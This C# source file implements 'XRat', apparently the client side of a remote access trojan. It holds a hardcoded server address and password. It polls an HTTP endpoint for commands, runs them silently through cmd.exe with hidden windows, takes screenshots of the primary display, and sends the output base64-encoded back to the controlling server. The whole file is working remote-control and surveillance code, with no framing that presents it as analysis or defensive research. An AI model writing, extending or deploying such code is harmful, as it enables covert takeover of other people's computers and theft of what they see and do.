using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace XRat.Client
{
    public enum ConnectionState
    {
        Disconnected,
        Connecting,
        Connected,
        Reconnecting,
        Failed
    }

    public enum ThreadState
    {
        Stopped,
        Starting,
        Running,
        Stopping,
        ThreadError
    }

    public enum StatusCode
    {
        Success,
        Failed,
        Timeout,
        ServerOnline,
        ServerOffline,
        ConnectionSuccess,
        ConnectionFailed,
        TaskSuccess,
        TaskFailed,
        Unknown
    }

    public class XRatClient
    {
        private const string SERVER_HOST = "192.168.44.1";
        private const int SERVER_PORT = 4000;
        private const string AUTH_PASSWORD = "dhhdf23";
        private const string MUTEX_NAME = "XRatClientMutex";
        private const string USER_AGENT = "XRatClient/2.0";

        private volatile ConnectionState _connectionState = ConnectionState.Disconnected;
        private volatile bool _shouldStop = false;
        private string _clientId;
        private Mutex _mutex;
        private string _serverUrl;

        // Thread management
        private volatile ThreadState _mainMonitorState = ThreadState.Stopped;
        private volatile ThreadState _connectionThreadState = ThreadState.Stopped;
        private volatile ThreadState _heartbeatState = ThreadState.Stopped;
        private volatile ThreadState _taskState = ThreadState.Stopped;

        private volatile bool _shouldStopMainMonitor = false;
        private volatile bool _shouldStopConnection = false;
        private volatile bool _shouldStopHeartbeat = false;
        private volatile bool _shouldStopTask = false;

        private volatile bool _serverOnline = false;
        private volatile bool _connectionTimeout = false;
        private volatile bool _connectionLost = false;

        private volatile bool _connectionReady = false;
        private volatile bool _connectionStable = false;
        private volatile bool _connectionStateReady = false;
        private volatile bool _taskThreadReady = false;

        private volatile StatusCode _lastHeartbeatStatus = StatusCode.Unknown;
        private volatile StatusCode _lastConnectionStatus = StatusCode.Unknown;
        private volatile StatusCode _lastTaskStatus = StatusCode.Unknown;

        private readonly object _statusLock = new object();
        private readonly ManualResetEventSlim _statusEvent = new ManualResetEventSlim(false);

        private HttpClient _httpClient;
        private int _sleepTime = 1; // Default 1 second

        public XRatClient()
        {
            InitializeConfig();
            GenerateClientId();
        }

        public async Task StartAsync()
        {
            Console.WriteLine("XRat Client V2 starting...");

            // Check process mutex
            if (!CheckProcessMutex())
            {
                Console.WriteLine("Another instance is already running!");
                return;
            }

            // Initialize HTTP client
            _httpClient = new HttpClient();
            _httpClient.Timeout = TimeSpan.FromSeconds(15);
            _httpClient.DefaultRequestHeaders.Add("User-Agent", USER_AGENT);

            // Start main monitor thread
            StartMainMonitor();

            Console.WriteLine("Client started. Press any key to exit...");

            // Keep the main thread alive
            while (!_shouldStop)
            {
                if (Console.KeyAvailable)
                {
                    Console.ReadKey(true);
                    break;
                }
                await Task.Delay(100);
            }

            Stop();
        }

        public void Stop()
        {
            Console.WriteLine("Stopping XRat Client V2...");

            try
            {
                _shouldStop = true;

                // Stop all threads
                StopMainMonitor();
                StopConnectionThread();
                StopHeartbeatThread();
                StopTaskThread();

                // Wait for threads to stop
                var startTime = DateTime.Now;
                while ((_mainMonitorState == ThreadState.Running || 
                       _connectionThreadState == ThreadState.Running || 
                       _heartbeatState == ThreadState.Running || 
                       _taskState == ThreadState.Running) && 
                       (DateTime.Now - startTime).TotalSeconds < 10)
                {
                    Thread.Sleep(100);
                }

                Console.WriteLine("All threads stopped successfully");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error stopping XRat Client V2: {ex.Message}");
            }

            _httpClient?.Dispose();
            _mutex?.Dispose();
            Console.WriteLine("XRat Client V2 stopped");
        }

        public string GetConnectionStatus()
        {
            switch (_connectionState)
            {
                case ConnectionState.Disconnected:
                    return "Disconnected";
                case ConnectionState.Connecting:
                    return "Connecting";
                case ConnectionState.Connected:
                    return "Connected";
                case ConnectionState.Reconnecting:
                    return "Reconnecting";
                case ConnectionState.Failed:
                    return "Failed";
                default:
                    return "Unknown";
            }
        }

        private void InitializeConfig()
        {
            _serverUrl = $"http://{SERVER_HOST}:{SERVER_PORT}";
        }

        private void GenerateClientId()
        {
            _clientId = $"client_{Process.GetCurrentProcess().Id}_{Environment.TickCount}";
        }

        private bool CheckProcessMutex()
        {
            try
            {
                _mutex = new Mutex(true, MUTEX_NAME, out bool createdNew);
                return createdNew;
            }
            catch
            {
                return false;
            }
        }

        private void StartMainMonitor()
        {
            if (_mainMonitorState != ThreadState.Stopped)
                return;

            _mainMonitorState = ThreadState.Starting;
            _shouldStopMainMonitor = false;

            var thread = new Thread(MainMonitorLoop)
            {
                IsBackground = true,
                Name = "MainMonitor"
            };
            thread.Start();

            _mainMonitorState = ThreadState.Running;
        }

        private void StopMainMonitor()
        {
            _shouldStopMainMonitor = true;
            _mainMonitorState = ThreadState.Stopping;
        }

        private void StartConnectionThread()
        {
            if (_connectionThreadState != ThreadState.Stopped)
                return;

            _connectionThreadState = ThreadState.Starting;
            _shouldStopConnection = false;

            var thread = new Thread(ConnectionLoop)
            {
                IsBackground = true,
                Name = "Connection"
            };
            thread.Start();

            _connectionThreadState = ThreadState.Running;
        }

        private void StopConnectionThread()
        {
            _shouldStopConnection = true;
            _connectionThreadState = ThreadState.Stopping;
        }

        private void StartHeartbeatThread()
        {
            if (_heartbeatState != ThreadState.Stopped)
                return;

            _heartbeatState = ThreadState.Starting;
            _shouldStopHeartbeat = false;

            var thread = new Thread(HeartbeatLoop)
            {
                IsBackground = true,
                Name = "Heartbeat"
            };
            thread.Start();

            _heartbeatState = ThreadState.Running;
        }

        private void StopHeartbeatThread()
        {
            _shouldStopHeartbeat = true;
            _heartbeatState = ThreadState.Stopping;
        }

        private void StartTaskThread()
        {
            if (_taskState != ThreadState.Stopped)
                return;

            _taskState = ThreadState.Starting;
            _shouldStopTask = false;

            var thread = new Thread(async () => await TaskLoop())
            {
                IsBackground = true,
                Name = "Task"
            };
            thread.Start();

            _taskState = ThreadState.Running;
        }

        private void StopTaskThread()
        {
            _shouldStopTask = true;
            _taskState = ThreadState.Stopping;
        }

        private void MainMonitorLoop()
        {
            while (!_shouldStopMainMonitor && !_shouldStop)
            {
                Thread.Sleep(100);

                // Step 1: Start heartbeat thread to detect server status
                if (_heartbeatState == ThreadState.Stopped && 
                    _connectionThreadState == ThreadState.Stopped && 
                    _taskState == ThreadState.Stopped)
                {
                    StartHeartbeatThread();
                }

                // Check if heartbeat detected server online
                if (_heartbeatState == ThreadState.Running && 
                    _connectionThreadState == ThreadState.Stopped && 
                    _taskState == ThreadState.Stopped)
                {
                    if (_lastHeartbeatStatus == StatusCode.ServerOnline)
                    {
                        StopHeartbeatThread();
                        
                        // Reset flags
                        _connectionReady = false;
                        _connectionStable = false;
                        _connectionStateReady = false;
                        _taskThreadReady = false;
                        _lastConnectionStatus = StatusCode.Unknown;
                        _lastTaskStatus = StatusCode.Unknown;

                        StartConnectionThread();
                        continue;
                    }
                }

                // Step 2: If connection successful, start task thread
                if (_connectionThreadState == ThreadState.Running && _taskState == ThreadState.Stopped)
                {
                    if (_lastConnectionStatus == StatusCode.ConnectionSuccess && 
                        _connectionState == ConnectionState.Connected && 
                        _connectionStateReady && 
                        _connectionStable)
                    {
                        Console.WriteLine("Connection successful, starting task thread");
                        _taskThreadReady = true;
                        StartTaskThread();
                    }
                }

                // Step 3: If connection failed, stop connection and start heartbeat
                if (_connectionThreadState == ThreadState.Running && _taskState == ThreadState.Stopped)
                {
                    if (_lastConnectionStatus == StatusCode.ConnectionFailed || 
                        _lastConnectionStatus == StatusCode.Timeout)
                    {
                        Console.WriteLine("Connection failed or timeout, stopping connection and starting heartbeat");
                        StopConnectionThread();
                        
                        // Reset flags
                        _connectionReady = false;
                        _connectionStable = false;
                        _connectionStateReady = false;
                        _taskThreadReady = false;
                        _lastConnectionStatus = StatusCode.Unknown;

                        StartHeartbeatThread();
                    }
                }

                // Step 4: If connection lost during task execution, stop all and start heartbeat
                if (_connectionThreadState == ThreadState.Running && _taskState == ThreadState.Running)
                {
                    if (_lastConnectionStatus == StatusCode.Failed || _connectionLost)
                    {
                        Console.WriteLine("Connection lost during task execution, stopping all threads and starting heartbeat");
                        StopConnectionThread();
                        StopTaskThread();
                        
                        // Reset flags
                        _connectionLost = false;
                        _connectionReady = false;
                        _connectionStable = false;
                        _connectionStateReady = false;
                        _taskThreadReady = false;
                        _lastConnectionStatus = StatusCode.Unknown;
                        _lastTaskStatus = StatusCode.Unknown;

                        StartHeartbeatThread();
                    }
                }
            }

            // Keep the main monitor running until explicitly stopped
            while (!_shouldStopMainMonitor && !_shouldStop)
            {
                Thread.Sleep(1000);
            }

            _mainMonitorState = ThreadState.Stopped;
            Console.WriteLine("Main monitor thread stopped");
        }

        private void ConnectionLoop()
        {
            _connectionState = ConnectionState.Connecting;

            // Try to connect with 8 second timeout
            var connectionStartTime = DateTime.Now;
            var timeoutDuration = TimeSpan.FromSeconds(8);

            bool connectionSuccess = false;
            StatusCode connectionStatus = StatusCode.Unknown;

            if (ConnectToServer())
            {
                var elapsed = DateTime.Now - connectionStartTime;
                if (elapsed <= timeoutDuration)
                {
                    _connectionState = ConnectionState.Connected;
                    _connectionReady = true;
                    _connectionStable = true;
                    _connectionStateReady = true;
                    connectionSuccess = true;
                    connectionStatus = StatusCode.ConnectionSuccess;
                    Console.WriteLine("Connected to server successfully within timeout");
                }
                else
                {
                    _connectionState = ConnectionState.Failed;
                    _connectionTimeout = true;
                    connectionStatus = StatusCode.Timeout;
                    Console.WriteLine("Connection timeout after 8 seconds");
                }
            }
            else
            {
                _connectionState = ConnectionState.Failed;
                _connectionTimeout = true;
                connectionStatus = StatusCode.ConnectionFailed;
                Console.WriteLine("Failed to connect to server");
            }

            ReportStatus(StatusCode.ConnectionSuccess, connectionStatus);

            // If connection successful, maintain connection
            if (connectionSuccess)
            {
                var lastHeartbeatTime = DateTime.Now;
                while (_connectionState == ConnectionState.Connected && 
                       !_shouldStopConnection && !_shouldStop)
                {
                    Thread.Sleep(1000);

                    // Check connection health every 8 seconds
                    var now = DateTime.Now;
                    var elapsed = now - lastHeartbeatTime;

                    if (elapsed.TotalSeconds >= 8)
                    {
                        var heartbeatData = $"{{\"clientId\":\"{_clientId}\"}}";
                        var response = SendHttpRequest("/api/heartbeat", "", heartbeatData, 5).GetAwaiter().GetResult();

                        if (string.IsNullOrEmpty(response) || !response.Contains("OK"))
                        {
                            _connectionState = ConnectionState.Disconnected;
                            _connectionLost = true;
                            ReportStatus(StatusCode.ConnectionSuccess, StatusCode.Failed);
                            break;
                        }

                        lastHeartbeatTime = now;
                    }
                }
            }

            // Wait for stop signal
            while (!_shouldStopConnection && !_shouldStop)
            {
                Thread.Sleep(100);
            }

            _connectionThreadState = ThreadState.Stopped;
            Console.WriteLine("Connection thread stopped");
        }

        private void HeartbeatLoop()
        {

            while (!_shouldStopHeartbeat && !_shouldStop)
            {
                Thread.Sleep(3000); // 3 second interval

                var heartbeatData = $"{{\"clientId\":\"{_clientId}\"}}";
                var response = SendHttpRequest("/api/heartbeat", "", heartbeatData, 10).GetAwaiter().GetResult();

                StatusCode status = StatusCode.Unknown;

                if (!string.IsNullOrEmpty(response))
                {
                    if (response.Contains("OK"))
                    {
                        _serverOnline = true;
                        status = StatusCode.ServerOnline;
                    }
                    else if (response.Contains("CLIENT_NOT_FOUND"))
                    {
                        _serverOnline = true;
                        status = StatusCode.ServerOnline;
                    }
                    else
                    {
                        _serverOnline = false;
                        status = StatusCode.ServerOffline;
                    }
                }
                else
                {
                    _serverOnline = false;
                    status = StatusCode.ServerOffline;
                }

                ReportStatus(StatusCode.ServerOnline, status);

                if (status == StatusCode.ServerOnline)
                {
                    Console.WriteLine("Heartbeat: Server detected online, giving main thread time to process...");
                    Thread.Sleep(100);
                }
            }

            _heartbeatState = ThreadState.Stopped;
            Console.WriteLine("Heartbeat thread stopped");
        }

        private async Task TaskLoop()
        {
            ReportStatus(StatusCode.TaskSuccess, StatusCode.Success);

            while (!_shouldStopTask && !_shouldStop)
            {
                Thread.Sleep(_sleepTime * 1000); // Use configurable sleep time

                if (_connectionState != ConnectionState.Connected || 
                    !_connectionStateReady || 
                    !_connectionStable)
                {
                    ReportStatus(StatusCode.TaskSuccess, StatusCode.Failed);
                    break;
                }

                // Send heartbeat to keep connection alive
                var heartbeatData = $"{{\"clientId\":\"{_clientId}\"}}";
                await SendHttpRequest("/api/heartbeat", "", heartbeatData, 5);

                // Query server commands
                var commandData = $"{{\"clientId\":\"{_clientId}\"}}";
                var response = await SendHttpRequest("/api/commands", "", commandData, 10);

                if (!string.IsNullOrEmpty(response))
                {
                    if (!response.Contains("\"command\":\"\"") && response.Contains("\"command\":\""))
                    {
                        await ParseAndProcessCommand(response);
                    }
                }
            }

            _taskState = ThreadState.Stopped;
        }

        private bool ConnectToServer()
        {
            try
            {
                return AuthenticateWithServer().GetAwaiter().GetResult();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Connection error: {ex.Message}");
                return false;
            }
        }

        private async Task<bool> AuthenticateWithServer()
        {
            var authData = $"{{\"clientId\":\"{_clientId}\",\"password\":\"{AUTH_PASSWORD}\"}}";
            var response = await SendHttpRequest("/api/auth", "POST", authData, 10);

            if (!string.IsNullOrEmpty(response))
            {
                return response.Contains("AUTH_OK");
            }

            return false;
        }

        private async Task ParseAndProcessCommand(string response)
        {
            var commandPos = response.IndexOf("\"command\":\"");
            var idPos = response.IndexOf("\"id\":\"");

            if (commandPos >= 0 && idPos >= 0)
            {
                var commandStart = commandPos + 11; // Length of "command":"
                var commandEnd = response.IndexOf("\"", commandStart);
                var command = response.Substring(commandStart, commandEnd - commandStart);

                var idStart = idPos + 6; // Length of "id":"
                var idEnd = response.IndexOf("\"", idStart);
                var commandId = response.Substring(idStart, idEnd - idStart);

                if (!string.IsNullOrEmpty(command) && command != "")
                {
                    await ProcessCommand(command, commandId);
                }
            }
        }

        private async Task ProcessCommand(string command, string commandId)
        {
            // Process command silently

            StatusCode taskStatus = StatusCode.Unknown;

            try
            {
                string result = "";
                
                // Handle different command types
                if (command == "screenshot")
                {
                    result = TakeScreenshot();
                }
                else if (command.StartsWith("sleep:"))
                {
                    var sleepTimeStr = command.Substring(6);
                    if (int.TryParse(sleepTimeStr, out var sleepTime) && sleepTime > 0 && sleepTime <= 300)
                    {
                        _sleepTime = sleepTime;
                        result = $"Sleep time updated to {sleepTime} seconds";
                    }
                    else
                    {
                        result = "Invalid sleep time. Must be between 1 and 300 seconds.";
                    }
                }
                else
                {
                    // Execute regular command
                    result = await ExecuteCommand(command);
                }

                // Command executed successfully

                SendCommandResult(commandId, result).Wait();
                taskStatus = StatusCode.TaskSuccess;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error executing command: {ex.Message}");
                SendCommandResult(commandId, $"Error: {ex.Message}").Wait();
                taskStatus = StatusCode.TaskFailed;
            }

            ReportStatus(StatusCode.TaskSuccess, taskStatus);
        }

        private async Task<string> ExecuteCommand(string command)
        {
            var guiPrograms = new[]
            {
                "calc", "notepad", "mspaint", "explorer", "control", "msconfig",
                "regedit", "taskmgr", "devmgmt.msc", "services.msc", "eventvwr.msc",
                "compmgmt.msc", "diskmgmt.msc", "perfmon.msc", "gpedit.msc"
            };

            var lowerCommand = command.ToLower();
            bool isGuiProgram = guiPrograms.Any(guiProg => lowerCommand.StartsWith(guiProg));

            if (isGuiProgram)
            {
                var startInfo = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c \"start \"\" {command}\"",
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                try
                {
                    using (var process = Process.Start(startInfo))
                    {
                        process?.WaitForExit(1000);
                        return $"GUI program '{command}' started successfully in background.";
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"Failed to start GUI program, error: {ex.Message}");
                    return $"Error: Failed to start GUI program";
                }
            }
            else
            {
                var startInfo = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c \"{command}\"",
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    CreateNoWindow = true,
                    StandardOutputEncoding = Encoding.GetEncoding("GBK"),
                    StandardErrorEncoding = Encoding.GetEncoding("GBK")
                };

                try
                {
                    using (var process = Process.Start(startInfo))
                    {
                        if (process != null)
                        {
                            var outputTask = process.StandardOutput.ReadToEndAsync();
                            var errorTask = process.StandardError.ReadToEndAsync();
                            
                            if (!process.WaitForExit(10000))
                            {
                                Console.WriteLine("Command execution timeout after 10 seconds, terminating process...");
                                process.Kill();
                                return $"Error: Command execution timeout after 10 seconds";
                            }

                            var output = await outputTask;
                            var error = await errorTask;
                            var result = output + error;
                            
                            Console.WriteLine($"Process exit code: {process.ExitCode}");
                            return result;
                        }
                        else
                        {
                            return "Error: Failed to create process";
                        }
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"CreateProcess failed, error: {ex.Message}");
                    return $"Error: Failed to create process: {ex.Message}";
                }
            }
        }

        private async Task SendCommandResult(string commandId, string result)
        {
            bool isScreenshot = result.Length > 1000 && IsBase64String(result);
            
            string responseData;
            
            if (isScreenshot)
            {
                responseData = $"{{\"commandId\":\"{commandId}\",\"response\":\"{result}\",\"encoding\":\"base64\"}}";
            }
            else
            {
                var encodedResult = Convert.ToBase64String(Encoding.UTF8.GetBytes(result));
                responseData = $"{{\"commandId\":\"{commandId}\",\"response\":\"{encodedResult}\",\"encoding\":\"base64\"}}";
            }

            var response = await SendHttpRequest("/api/response", "POST", responseData, 10);
            Console.WriteLine($"Command result sent: {response}");
        }
        
        /// <summary>
        /// 检查字符串是否为有效的Base64格式
        /// </summary>
        private bool IsBase64String(string s)
        {
            if (string.IsNullOrEmpty(s) || s.Length < 100)
                return false;

            // 检查长度是否为4的倍数
            if (s.Length % 4 != 0)
                return false;

            // 检查是否包含base64字符
            foreach (char c in s)
            {
                if (!char.IsLetterOrDigit(c) && c != '+' && c != '/' && c != '=')
                    return false;
            }

            try
            {
                Convert.FromBase64String(s);
                return true;
            }
            catch
            {
                return false;
            }
        }

        private async Task<string> SendHttpRequest(string endpoint, string method, string data, int timeoutSeconds)
        {
            var url = _serverUrl + endpoint;
            var actualMethod = string.IsNullOrEmpty(method) ? "POST" : method;

            try
            {
                using (var cts = new CancellationTokenSource(TimeSpan.FromSeconds(timeoutSeconds)))
                {
                    HttpContent content = null;
                    if (actualMethod == "POST" && !string.IsNullOrEmpty(data))
                    {
                        content = new StringContent(data, Encoding.UTF8, "application/json");
                    }

                    HttpResponseMessage response;
                    if (actualMethod == "GET")
                    {
                        var requestUrl = string.IsNullOrEmpty(data) ? url : $"{url}?data={Uri.EscapeDataString(data)}";
                        response = await _httpClient.GetAsync(requestUrl, cts.Token);
                    }
                    else
                    {
                        response = await _httpClient.PostAsync(url, content, cts.Token);
                    }

                    var responseContent = await response.Content.ReadAsStringAsync();
                    return responseContent;
                }
            }
            catch (OperationCanceledException)
            {
                Console.WriteLine($"Connection timeout after {timeoutSeconds} seconds");
                return "Error: Connection timeout";
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Connection error: {ex.Message}");
                return $"Error: {ex.Message}";
            }
        }

        private string TakeScreenshot()
        {
            try
            {
                using (var bitmap = new Bitmap(Screen.PrimaryScreen.Bounds.Width, Screen.PrimaryScreen.Bounds.Height))
                using (var graphics = Graphics.FromImage(bitmap))
                {
                    graphics.CopyFromScreen(0, 0, 0, 0, bitmap.Size);
                    
                    using (var ms = new MemoryStream())
                    {
                        bitmap.Save(ms, ImageFormat.Png);
                        return Convert.ToBase64String(ms.ToArray());
                    }
                }
            }
            catch (Exception ex)
            {
                return $"Screenshot error: {ex.Message}";
            }
        }

        private void ReportStatus(StatusCode expectedStatus, StatusCode actualStatus)
        {
            lock (_statusLock)
            {
                if (expectedStatus == StatusCode.ServerOnline)
                {
                    _lastHeartbeatStatus = actualStatus;
                }
                else if (expectedStatus == StatusCode.ConnectionSuccess)
                {
                    _lastConnectionStatus = actualStatus;
                }
                else if (expectedStatus == StatusCode.TaskSuccess)
                {
                    _lastTaskStatus = actualStatus;
                }

                _statusEvent.Set();
                Console.WriteLine($"Status reported: Expected={expectedStatus}, Actual={actualStatus}");
            }
        }
    }
}
